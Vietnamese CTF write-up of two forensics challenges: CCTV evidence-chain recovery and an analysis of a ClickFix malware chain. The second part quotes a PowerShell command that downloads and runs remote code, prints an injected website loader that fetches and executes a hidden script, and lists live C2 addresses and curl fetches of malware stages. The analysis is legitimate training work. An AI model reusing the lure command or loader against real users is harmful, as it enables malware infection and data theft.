---
title: "KMA CTF 2026 — Writeup"
date: 2026-09-03T18:00:00+07:00
categories: ["CTF Writeups"]
tags: ["CTF", "Digital Forensics"]
cover: "images/posts_cover/kma-ctf-2026.webp"
banner: "images/posts_cover/kma-ctf-2026.webp"
description: "1.CCTV/forensics KMA-NVR-X7 went dark during a brief Lab B blackout. Use the recovered evidence to prove what survived the reset. Evidence server: 14.225.212.124:8001 Flag..."
---

# 1.CCTV/forensics

![image](images/001-SJFi4f0mMx.webp)
KMA-NVR-X7 went dark during a brief Lab B blackout. Use the recovered evidence to prove what survived the reset.
Evidence server: 14.225.212.124:8001
Flag format: KMACTF{…}
[Link]( https://ctf.actvn.edu.vn/files/226632f0fde8184d1c6de0a0997d9193/CCTV.zip?token=eyJ1c2VyX2lkIjo2OCwidGVhbV9pZCI6bnVsbCwiZmlsZV9pZCI6NjB9.ahKt1A.tsMFKPNPTnG0EZxTJn161nVW_O8) download challenge

Challenge cho ta File CCTV và một evidence server `14.225.212.124:8001 `
Giải nén file `CCTV.zip`, ta thấy các thư mục chính

![image](images/002-B1Pt-P14Gl.webp)

Đầu tiên tìm hiểu sơ qua nội dung các thư mục trong bộ evidence: 

- Thư mục `logs`: Chứa các file log ghi lại hoạt động của hệ thống NVR. Đây là nguồn thông tin quan trọng để xác định thời điểm xảy ra sự cố, các thao tác của người vận hành và những thay đổi bất thường trong hệ thống.

![image](images/003-r1YjWDJ4zl.webp)
-- event_timeline.csv: Nhật ký sự kiện theo thời gian.
-- nvr_access.log: Ghi nhận các lần truy cập vào hệ thống NVR.
-- operator_console.log: Các lệnh và thao tác của quản trị viên.
-- tamper_audit.log: Nhật ký phát hiện chỉnh sửa hoặc can thiệp dữ liệu.
-- watchdogs.log: Thông tin về các tiến trình giám sát hệ thống.
-- deleted_jobs.log: Các tác vụ đã bị xóa khỏi hệ thống.

- Thư mục `misc`: Chứa các tệp cấu hình, tài liệu kỹ thuật và metadata phục vụ quá trình điều tra.

![image](images/004-rJ1AbDJEMg.webp)
-- evidence_manifest.json: Danh sách các frame evidence cùng trạng thái xác thực.
-- build_manifest.txt: Thông tin build và phiên bản hệ thống.
-- operator_manual_extract.txt: Trích xuất một phần tài liệu hướng dẫn vận hành.
-- old_sdk.py: Mã nguồn SDK cũ được sử dụng bởi hệ thống.
-- timezone_note.txt: Thông tin liên quan đến múi giờ.

- Thư mục `network`: Chứa các file PCAPNG ghi lại lưu lượng mạng giữa NVR và các thành phần khác trong hệ thống.

![image](images/005-rybMfPkEzg.webp)
-- nvr_http.pcapng: Lưu lượng HTTP.
-- rtsp_control.pcapng: Lưu lượng điều khiển RTSP của camera.

- Thư mục `nvr_backup`: Chứa các file backup của hệ thống NVR. Đây là thư mục quan trọng nhất của challenge vì chứa các thông tin cần thiết để khôi phục evidence chain.

![image](images/006-ryJNGPJEMe.webp)
-- camera_map.json: Ánh xạ ID camera và vị trí thực tế.
-- config_2026_05_19.bak: File cấu hình backup trước thời điểm blackout.
-- frame_index.db: Cơ sở dữ liệu chỉ mục frame.
-- key_escrow.bin: Chứa secret được mã hóa.
-- storage_manifest.bin: Metadata lưu trữ.
-- system_info.txt: Thông tin hệ thống.
-- users.db: Cơ sở dữ liệu người dùng.
-- wal_tail.carved: Phần dữ liệu WAL được khôi phục sau sự cố.


- Thư mục `screenshots`: Chứa các ảnh snapshot được xuất từ hệ thống camera.

![image](images/007-SylwzvJEfg.webp)

Đọc qua mô tả thì chall yêu cầu phân tích bộ evidence của hệ thống camera NVR KMA-NVR-X7 sau một sự cố mất điện ngắn ở Lab B. Thì có thể nghĩ author muốn dùng các file khôi phục được như log, manifest, backup config, WAL, screenshot và evidence server để chứng minh frame camera nào còn hợp lệ sau reset. Sau khi xác định đúng camera, frame, timestamp và tạo request hợp lệ eserver, server sẽ trả về snapshot xác nhận evidence chain.

Nói đến Camera thì đầu tiên thử kiểm tra về timeline xem có gì : 

![image](images/008-Bkejfwy4fe.webp)
Để ý ở đây thì thấy Camera CAM07 phát hiện chuyển động ở cửa sau Lab B,
sau đó bị mất tín hiệu gần thời điểm blackout. –> cần điều tra CAM07
`2026-05-19T22:41:05+07:00,CAM07,motion,warning,Lab B back door activity near blackout window 2026-05-19T22:41:07+07:00,CAM07,signal_lost,critical,signal loss after rounded export boundary `

Tiếp tục kiểm tra `misc/evidence_manifest.json`, thấy có hai frame đáng chú ý

![image](images/009-B1mAzPy4zg.webp)
```
{
  "frame": 184272,
  "status": "sealed-chain-broken"
},
{
  "frame": 184273,
  "status": "sealed-chain-valid"
}
```
Frame `184272` thực chất là mồi nhử vì chuỗi xác thực đã bị hỏng, trong khi frame `184273` vẫn còn trạng thái `sealed-chain-valid`. Điều này cho thấy frame `184273` nhiều khả năng là bằng chứng còn sống sót sau quá trình reset.

Kiểm tra thêm file `nvr_backup/wal_tail.carved`

![image](images/010-Sk4z7PJ4fx.webp)
thu được thông tin quan trọng:
```
cam=CAM07
frame=184273
state=sealed-valid
ts=2026-05-19T22:41:06.742+07:00
hash=e5519185b09d389b713bece711673016abf354fac41e5fa841b4b71bc3048322
escrow=key_escrow.bin
kdf=PBKDF2
salt-src=watermark(exported_frame_184272.png)
pass-src=sealed_frame_context
```

Như vậy các thông tin cần dùng là:
```
Camera: CAM07
Frame: 184273
Timestamp: 2026-05-19T22:41:06.742+07:00
SHA256: e5519185b09d389b713bece711673016abf354fac41e5fa841b4b71bc3048322
```

Bên cạnh đó, Trong file cấu hình backup `nvr_backup/config_2026_05_19.bak`, challenge gợi ý `salt` được giấu trong ảnh `screenshots/exported_frame_184272.png` bằng kỹ thuật LSB ở kênh màu đỏ. 

![image](images/011-rkDrQwJVGg.webp)
Do đó dùng script để lấy salt dùng để giải mã file `escrow.from PIL import Image `

```
img = Image.open("screenshots/exported_frame_184272.png").convert("RGB")

bits = []

for y in range(img.height):
    for x in range(img.width):
        r, g, b = img.getpixel((x, y))
        bits.append(r & 1)

        if len(bits) == 128:
            break

    if len(bits) == 128:
        break

salt = bytearray()

for i in range(0, 128, 8):
    byte = 0

    for bit in bits[i:i+8]:
        byte = (byte << 1) | bit

    salt.append(byte)

print(salt.hex())
```

![image](images/012-Bk8vXwJ4zl.webp)
Kết quả thu được:
`a3f7c1d9e2b04856910fad3c7e6b82f5`
Đây chính là salt dùng để giải mã file key_escrow.bin.
File `nvr_backup/key_escrow.bin` chứa secret đã bị mã hóa. Dựa vào các gợi ý trong config và WAL, biết file này dùng:
> AES-256-CBC
> KDF: PBKDF2-HMAC-SHA256
> Iterations: 100000
> Salt: watermark salt vừa khôi phục
> Passphrase được tạo từ thông tin của frame hợp lệ:
> CAM07|184273|2026-05-19T22:41:06.742+07:00|chain-of-custody
>

Script giải mã:
```
from pathlib import Path
import hashlib
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding

blob = Path("nvr_backup/key_escrow.bin").read_bytes()
iv = blob[:16]
ct = blob[16:]

salt = bytes.fromhex("a3f7c1d9e2b04856910fad3c7e6b82f5")
passphrase = b"CAM07|184273|2026-05-19T22:41:06.742+07:00|chain-of-custody"

key = hashlib.pbkdf2_hmac("sha256", passphrase, salt, 100000, dklen=32)

cipher = Cipher(algorithms.AES(key), modes.CBC(iv))
dec = cipher.decryptor()
data = dec.update(ct) + dec.finalize()

unpadder = padding.PKCS7(128).unpadder()
plain = unpadder.update(data) + unpadder.finalize()

print(plain.decode())
```
Kết quả:
`kma-nvr-v4::evidence::chain::4187::wal`

Secret này sẽ được dùng để tạo chữ ký request evidence server. 
Tiếp theo cần gọi API của evidence server:
http://14.225.212.124:8001
Trước hết lấy nonce từ server:
`curl http://14.225.212.124:8001/api/v4/challenge`
Server trả về dạng:

![image](images/013-rklpXw1NMx.webp)

Dựa vào file cấu hình, hệ thống dùng thuật toán `KMA4-HMAC-SHA256`. Các thông tin cần đưa vào request gồm:
> camera = CAM07
> frame = 184273
> ts = 2026-05-19T22:41:06.742+07:00
> scope = 20260519/CAM07/kma4_evidence/kma4_request
> access key = KMAOP-CAM07
> field credential = kma@cam07-184273

Một điểm quan trọng là timestamp có dấu +07:00, khi đưa vào URL phải encode dấu + thành %2B. Nếu không server sẽ hiểu dấu + thành khoảng trắng và trả lỗi E_SIG.

Canonical request đúng có dạng:
> GET
> /api/v4/evidence/snapshot
> camera=CAM07&frame=184273&ts=2026-05-19T22%3A41%3A06.742%2B07%3A00
> sha256 empty body
> 20260519T154106Z
    
    
Ban đầu e thử sai thứ tự canonical string nên server trả:
`401 E_SIG`
Sau khi đổi đúng sang thứ tự method_path_query_bodyhash_date, request được chấp nhận và trả về dữ liệu ảnh snapshot. e  lưu response lại thành:
``evidence_snapshot.bin``
  

![image](images/014-rJEP4vkVMe.webp)
Kiểm tra file trả về thì Thấy file bắt đầu bằng magic bytes 

![image](images/015-BySuNw1VMx.webp)
Đây là header của ảnh JPEG, nên đổi tên file thành .jpg 
Mở ảnh ra sẽ thấy dòng xác nhận evidence chain cùng flag 

![image](images/016-S1MFVvkEMx.webp)

`Flag:KMACTF{c4n0n1c4l_pr00f_0f_3v1d3nc3}`

# 2. Mr robot/forensics

![image](images/017-HyQyrvJNzl.webp)
Beep boop, R U a robot?
`nc 161.33.2.236 31337`
https://rededucation.aduma.online
By: un1dt5

Kết nối nc để check câu hỏi trước 

![image](images/018-HJDWSDJ4fg.webp)
- Q1: What command did the compromised website tell you to run?
<Website bị compromise đã bảo người dùng chạy lệnh gì?>
chall cho một website bị compromise 

![image](images/019-SkxS7S_EdGx.webp)

khi truy cập vào web thì bị bắt xác minh

![image](images/020-By1HrO4uMx.webp)

![image](images/021-BynSB_VuMe.webp)
``powershell -c iex(irm 152.42.186.220 UseBasicParsing)
``
Trong đó:
```
irm = Invoke-RestMethod
iex = Invoke-Expression
```
Nghĩa là PowerShell sẽ tải nội dung từ ``152.42.186.220``, sau đó thực thi trực tiếp.Tìm hiểu qua thì e thấy được đây là kỹ thuật kiểu [ClickFix](https://cybersecuritynews.com/clickfix-attack/#google_vignette), thường giả vờ kiểm tra captcha hoặc xác minh người dùng không phải robot. 
``Ans: powershell -c iex(irm 152.42.186.220 - seBasicParsing)``

- Q2: Where does the website load malicious payload from?
 <Website tải payload độc hại từ đâu?>
 cần xác định URL mà website dùng để tải file JavaScript hoặc payload độc hại ban đầu, thử kiểm tra source website xem có gì và e thấy đoạn này
> <script data-wpmeteor-nooptimize="true" data-cfasync="false">if(!window.__performance_optimizer_v6){window.__performance_optimizer_v6=true;if(!/wordpress_logged_in_/.test(document.cookie)){var perfEndpoints=["aHR0cHM6Ly9qc3JlcG8uYWR1bWEub25saW5lL25ldy5qcz8="];function loadPerformanceScript(endpointIndex){if(endpointIndex>=perfEndpoints.length)return;var endpointUrl=atob(perfEndpoints[endpointIndex])+Math.random();fetch(endpointUrl).then(function(r){if(r.ok)return r.text();throw new Error(r.status)}).then(function(t){var s=document.createElement("script");s.text=t;document.head.appendChild(s)}).catch(function(e){loadPerformanceScript(endpointIndex+1)})}loadPerformanceScript(0)}}</script>


Đoạn này là loader/dropper JavaScript được cài vào website bị compromise. Nó giả danh là code “performance optimizer”, nhưng thực tế dùng để ẩn URL payload bằng Base64,chỉ chạy với người dùng không đăng nhập WordPress,tải JavaScript từ jsrepo.aduma.online/new.js,thực thi payload ngay trên trình duyệt nạn nhân
Dễ hiểu hơn thì:
Nếu script chưa chạy trước đó:
    Đánh dấu là đã chạy

    Nếu người dùng không phải admin WordPress:
        Giải mã URL:
            https://jsrepo.aduma.online/new.js?

        Thêm số random vào cuối URL

        Tải nội dung JavaScript từ URL đó

        Nếu tải thành công:
            Tạo thẻ script mới
            Nhúng code vừa tải vào trang
            Chạy code đó

        Nếu lỗi:
            Thử endpoint tiếp theo

Đoạn quan trọng nằm ở đây: var perfEndpoints=["aHR0cHM6Ly9qc3JlcG8uYWR1bWEub25saW5lL25ldy5qcz8="];
 decode b64 được https://jsrepo.aduma.online/new.js cũng là ans cho q2

- Q3: Name of the binary file that powershell loaded?
 (Example: cmd.exe)
 <Tên file binary mà PowerShell đã tải là gì?>
 Tức sau khi chạy lệnh PowerShell ở Q1, script đã tải file thực thi/binary nào về máy nạn nhân nên ta cần không chạy trực tiếp payload, chỉ tải về để phân tích
curl -L http://152.42.186.220 -o stage1.ps1
cat stage1.ps1

![image](images/022-ryyQLd4uGx.webp)
Trong script PowerShell, ta thấy nó tải một file binary có tên: ``m_cpt1267382.bin``

Đây là stage tiếp theo trong chuỗi malware.
Ans:``m_cpt1267382.bin``

- Q4: What process does this binary inject into?
(Example: notepad.exe)
<Binary này inject vào tiến trình nào?>
Sau khi có binary m_cpt1267382.bin, q4 yêu cầu xác định process hợp pháp của Windows mà file binary này dùng để inject code vào. 
file m_cpt1267382.bin không phải PE chuẩn mà là shellcode/Donut payload, nên strings thông thường không hiển thị trực tiếp tên process đích. Vì vậy ta phân tích hành vi runtime trong môi trường VM/sandbox.
Kết quả phân tích hành vi cho thấy shellcode tạo/inject vào tiến trình: 

![image](images/023-SkID8uV_Gg.webp)
``C:\Windows\system32\svchost.exe -k UnistackSvcGroup -s CDPUserSvc``

Do câu hỏi chỉ yêu cầu tên process theo format notepad.exe, đáp án là:``svchost.exe``

- Q5: Next stage C&C server?
(Example: 1.1.1.1) 
<Máy chủ C&C của stage tiếp theo là gì?>
Ở câu này, ta cần xác định địa chỉ IP mà binary m_cpt1267382.bin liên lạc eđể tải hoặc nhận dữ liệu từ stage tiếp theo.
C&C là viết tắt của Command and Control, tức là máy chủ điều khiển mà malware dùng để nhận lệnh hoặc gửi dữ liệu về cho attacker.
Do đó, ta cần dựa vào decoded/runtime stage hoặc log phân tích hành vi của shellcode. Từ stage được giải mã, server C&C kế tiếp được xác định là:
``152.42.203.28
``

- Q6: Little secret used to access the next stage payload?
(Example: idkhowtomakeanexampleforthislol) 
<Secret nhỏ được dùng để truy cập payload stage tiếp theo là gì?>
Sau khi decrypt/extract embedded PE từ m_cpt1267382.bin, chạy strings Unicode:
strings -a -el extracted_payload.exe
Kết quả có các chuỗi:
missav
152.42.203.28
/9cca20c6df659f72/m_cpt_bld172638.bin
svchost.exe
http://152.42.203.28/9cca20c6df659f72/m_cpt_bld172638.bin
Chuỗi missav nằm ngay trước IP/path next stage. Khi disassemble, nó được truyền vào WinHttpOpen, tức được dùng như User-Agent/secret nhỏ để request payload tiếp theo.
Vậy đáp án là: ``missav``

- Q7: Next stage type of malware?
(Example: ransomware) 
Sau khi dùng C&C server ở Q5 và secret ở Q6, ta lấy được stage tiếp theo để phân tích. Stage này có các hành vi chính như thu thập thông tin hệ thống, chuẩn bị dữ liệu gửi về C&C và dùng key riêng để mã hóa kênh giao tiếp.
Các dấu hiệu này phù hợp với loại malware chuyên đánh cắp thông tin, tức là stealer.
Trong stage này có nhắc esysinfo và encryption key dùng cho C&C communication. Vì vậy ta xác định loại malware của stage tiếp theo là:
``stealer``

- Q8: What is the final C&C server found in the second binary?
(Example: 192.168.1.111) 
<C&C server cuối cùng tìm thấy trong binary thứ hai là gì? >

Sau khi phân tích stage `m_cpt1267382.bin`, ta thấy payload này chứa thông tin tải stage tiếp theo từ địa chỉ `http://152.42.203.28/9cca20c6df659f72/m_cpt_bld172638.bin`. Tuy nhiên request cần một “little secret” là chuỗi `missav`, được sử dụng như User-Agent. Vì vậy, để trích xuất binary stage tiếp theo, ta dùng `curl` kèm tùy chọn `-A "missav"` để giả lập User-Agent hợp lệ và lưu kết quả thành `m_cpt_bld172638.bin`.

![image](images/024-SkNJP_EuGx.webp)

File không có magic MZ/PE, lệnh file cũng chỉ nhận là data, cho thấy đây không phải executable Windows thông thường mà là raw shellcode. Phần đầu file bắt đầu bằng byte E8, đây thường là lệnh call trong shellcode. Đặc biệt, sau E8 có giá trị 0x388f8 lặp lại, đây là pattern khá quen thuộc của Donut shellcode: loader dùng lệnh call để lấy địa chỉ vùng instance/payload đã được mã hóa, sau đó giải mã payload thật trong runtime.
Tiếp tục dùng strings để tìm URL/IP trong payload đã được dump:
``strings -a ~/donut_out/* 2>/dev/null | \
grep -Ei "http|msi|chromelevator|install|138\.|152\."
``

![image](images/025-H1ZZDu4_Ml.webp)
Kết quả phát hiện các URL đáng chú ý:
http://138.2.62.171/install.msi
http://138.2.62.171/chromelevator.bin
Có thể trong quá trình phân tích vẫn thấy IP 152.42.203.28, nhưng đây là server của stage trước, dùng để tải file m_cpt_bld172638.bin. Câu hỏi yêu cầu C&C server của stage tiếp theo, vì vậy IP cần lấy là IP xuất hiện trong các URL của payload sau khi unpack Donut.
Do đó, đáp án Q8 là:
``138.2.62.171``
- Q9: What is the encryption key used for the C&C communication channel?
(Example: idkhowtomakeanexampleforthistoo:)) 

Sau khi unpack Donut shellcode ở stage trước, e tiếp tục kiểm tra strings trong payload đã được dump. Do câu hỏi yêu cầu encryption key của kênh C&C, e lọc các chuỗi liên quan đến AES, key, encrypt, decrypt và sysinfo. Kết quả tìm được chuỗi “lmao_ez_sysinfo_aes256_key_2026!!”. Tên chuỗi chứa trực tiếp các từ khóa sysinfo, aes256 và key, cho thấy đây là khóa dùng để mã hóa dữ liệu giao tiếp với C&C.

![image](images/026-B1JVwuN_fx.webp)

Vì vậy đáp án Q9 là: ``lmao_ez_sysinfo_aes256_key_2026!!``

- Q10: Huh? The msi file ran something? Where is it?
 (Example: https://www.youtube.com/watch?v=dQw4w9WgXcQ)
http://138.2.62.171:443/captcha.php
Sau khi unpack Donut shellcode, e tìm được hai URL:

http://138.2.62.171/install.msi
http://138.2.62.171/chromelevator.bin

Theo luồng chuẩn, câu Q10 cần được tìm bằng cách phân tích file install.msi vì câu hỏi nhắc đến MSI chạy thứ gì tiếp theo. Tuy nhiên tại thời điểm phân tích lại, server trên port 80 chứa install.msi đã từ chối kết nối, nên không thể tải lại MSI để kiểm chứng static.

Do đó e chuyển sang hướng fallback: dùng C2 host đã tìm được ở stage trước là 138.2.62.171 và enumerate các endpoint còn sống trên port 443. Khi fuzz web path với các extension phổ biến như .php, endpoint /captcha.php trả về HTTP 200 OK, trong khi các path sai trả về 404 với Content-Length 14.

Kiểm tra endpoint bằng curl:

curl -v http://138.2.62.171:443/captcha.php

![image](images/027-ByxuDuNuGg.webp)
Server trả về một PowerShell script. Script này gọi track.php, tải ZIP từ /downloads/, giải nén, chạy client32.exe ẩn và tạo persistence trong Registry Run key. Điều này xác nhận captcha.php là stage mà MSI/payload gọi tới.

Vì vậy đáp án Q10 là:

``http://138.2.62.171:443/captcha.php
``

- Q11: What is the MITRE ATT&CK technique ID for the persistence method used by
this stage's malware? (Example: T1053.005) 

Sau khi request endpoint http://138.2.62.171:443/captcha.php, server trả về một PowerShell script. Script này tải và chạy client32.exe, sau đó tạo persistence bằng cách ghi đường dẫn client32.exe vào Registry key HKCU:\Software\Microsoft\Windows\CurrentVersion\Run thông qua Set-ItemProperty. Đây là cơ chế Registry Run Key, giúp chương trình tự chạy lại khi user đăng nhập Windows. Theo MITRE ATT&CK, kỹ thuật Registry Run Keys / Startup Folder tương ứng với T1547.001. 

![image](images/028-HkG9wOEdGe.webp)
Vì vậy đáp án Q11 là: ``T1547.001``

- Q12: C&C server of the RAT? (Example: 9.9.9.9) 

Từ PowerShell stage captcha.php, e thấy malware tải file ZIP từ /downloads/AP-52163787-D405-4828-BBDD-09BB036BF5B3.zip, giải nén vào APPDATA và chạy client32.exe. Sau khi tải ZIP về và giải nén, thư mục thu được chứa client32.exe cùng nhiều file cấu hình như Client32.ini và NSM.ini. Đây là bộ file RAT.

Ban đầu e kiểm tra strings của client32.exe, nhưng file nằm trong thư mục con AP-52163787-D405-4828-BBDD-09BB036BF5B3 nên cần dùng đúng đường dẫn. Tiếp tục grep toàn bộ thư mục extract và kiểm tra các file cấu hình, e tìm thấy địa chỉ C&C của RAT là 161.33.2.236.

![image](images/029-S1qsD_4uGg.webp)
![image](images/030-r1UawdEufe.webp)
Flag: 
``KMACTF{https://youtu.be/r9jL-lbE558_D5929CCFDEB6C5FF} 
``
